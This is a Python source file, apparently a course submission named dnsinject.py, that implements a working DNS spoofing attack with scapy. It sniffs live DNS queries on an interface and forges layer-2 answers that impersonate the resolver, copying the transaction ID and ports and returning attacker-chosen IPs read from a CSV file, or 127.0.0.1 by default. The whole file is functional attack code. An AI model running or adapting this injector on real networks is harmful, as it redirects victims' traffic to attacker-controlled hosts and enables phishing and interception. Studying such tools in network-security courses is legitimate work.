#!/usr/bin/env python3

"""
dnsinject.py
------------
Final Submission Version
- Layer 2 Injection (bypasses macOS routing issues)
- Strict CSV Header Check (fixes 'subdomain' bug)
"""

import argparse
import csv
import os
import sys
from datetime import datetime
from collections import defaultdict

# SCAPY IMPORTS
from scapy.all import (
    sniff,
    IP,
    UDP,
    DNS,
    DNSQR,
    DNSRR,
    Ether,
    sendp,
)

############################################################
# 1. ARGUMENT PARSING
############################################################

def parse_args():
    parser = argparse.ArgumentParser(description="DNS Injector", add_help=False)
    parser.add_argument("-i", "--interface", help="Network interface", required=True)
    parser.add_argument("-h", "--hostnames", help="CSV file", required=False)
    parser.add_argument("-f", "--pcap", help="Offline pcap", required=False)
    parser.add_argument("-o", "--outdir", help="Output directory", default="out")
    return parser.parse_args()


############################################################
# 2. CSV LOADER (FIXED)
############################################################

def load_hostname_map(csv_path):
    mapping = {}
    if not csv_path: return mapping
    if not os.path.isfile(csv_path):
        print(f"[ERROR] Hostname file not found: {csv_path}")
        sys.exit(1)

    with open(csv_path) as f:
        reader = csv.reader(f)
        for row in reader:
            if len(row) < 2: continue

            raw_host = row[0].strip()
            raw_ip = row[1].strip()

            # --- STRICT HEADER CHECK ---
            # Only skip if the line is EXACTLY "Domain,Fake_IP"
            # This fixes the bug where "subdomain..." was being skipped
            if raw_host.lower() == "domain" or raw_ip.lower() == "fake_ip":
                continue
            # ---------------------------

            mapping[raw_host.lower()] = raw_ip
    return mapping


############################################################
# 3. BUILD PLAN
############################################################

def build_forged_response_plan(pkt, mapping):
    dns = pkt[DNS]
    qname = dns.qd.qname.decode().rstrip(".")
    txid = dns.id
    client_ip = pkt[IP].src
    resolver_ip = pkt[IP].dst
    client_port = pkt[UDP].sport
    forged_ip = mapping.get(qname.lower(), "127.0.0.1")

    return {
        "timestamp": datetime.utcnow().isoformat() + "Z",
        "query_name": qname,
        "txid": txid,
        "client_ip": client_ip,
        "client_port": client_port,
        "resolver_ip": resolver_ip,
        "forged_ip": forged_ip,
        "response_plan": {
            "ip_src": resolver_ip,
            "ip_dst": client_ip,
            "udp_sport": 53,
            "udp_dport": client_port,
            "dns_id": txid,
            "answer_ip": forged_ip,
        }
    }


############################################################
# 4. SENDING FUNCTION (LAYER 2)
############################################################

def send_forged_response(plan, original_pkt, interface):
    p_details = plan["response_plan"]

    # IP Layer
    ip_layer = IP(src=p_details["ip_src"], dst=p_details["ip_dst"])

    # UDP Layer
    udp_layer = UDP(sport=p_details["udp_sport"], dport=p_details["udp_dport"])

    # DNS Layer
    dns_layer = DNS(
        id=p_details["dns_id"],
        qr=1, aa=1, rd=0,
        qd=DNSQR(qname=plan["query_name"]),
        an=DNSRR(rrname=plan["query_name"], type='A', rdata=p_details["answer_ip"], ttl=100)
    )

    # Ethernet Layer (Swap MACs)
    ether_layer = Ether(
        src=original_pkt[Ether].dst,
        dst=original_pkt[Ether].src
    )

    spoofed_pkt = ether_layer / ip_layer / udp_layer / dns_layer

    # Send Layer 2
    sendp(spoofed_pkt, iface=interface, verbose=0)


############################################################
# 5. PACKET HANDLER
############################################################

def handle_packet(pkt, mapping, stats, out_file, args):
    if not pkt.haslayer(DNS): return
    if not pkt.haslayer(IP): return
    if not pkt.haslayer(Ether): return
    if pkt[DNS].qr != 0: return
    if pkt[DNS].qd.qtype != 1: return

    plan = build_forged_response_plan(pkt, mapping)
    qname = plan['query_name']

    if args.hostnames and qname not in mapping:
        return

    out_file.write(str(plan) + "\n")
    out_file.flush()

    stats["count"] += 1
    stats["hosts"][qname] += 1

    print(f"[INJECTING] {qname} -> {plan['forged_ip']} (txid={plan['txid']})")

    send_forged_response(plan, pkt, args.interface)


############################################################
# 6. MAIN
############################################################

def main():
    args = parse_args()
    os.makedirs(args.outdir, exist_ok=True)
    mapping = load_hostname_map(args.hostnames)

    if args.hostnames:
        print(f"[*] Loaded {len(mapping)} targets from CSV.")

    out_path = os.path.join(args.outdir, "plans.txt")
    out_file = open(out_path, "a")
    stats = {"count": 0, "hosts": defaultdict(int)}

    if not args.pcap and os.geteuid() != 0:
        print("[ERROR] Sniffing requires root (sudo).")
        sys.exit(1)

    try:
        if args.pcap:
            sniff(offline=args.pcap,
                  prn=lambda pkt: handle_packet(pkt, mapping, stats, out_file, args),
                  store=False)
        else:
            print(f"[*] Listening on {args.interface}...")
            sniff(iface=args.interface,
                  filter="udp port 53",
                  prn=lambda pkt: handle_packet(pkt, mapping, stats, out_file, args),
                  store=False)

    except KeyboardInterrupt:
        pass
    finally:
        out_file.close()
        summary_file = os.path.join(args.outdir, "summary.txt")
        with open(summary_file, "w") as sf:
            sf.write(str(stats))
        print("\n[SUMMARY]", stats)

if __name__ == "__main__":
    main()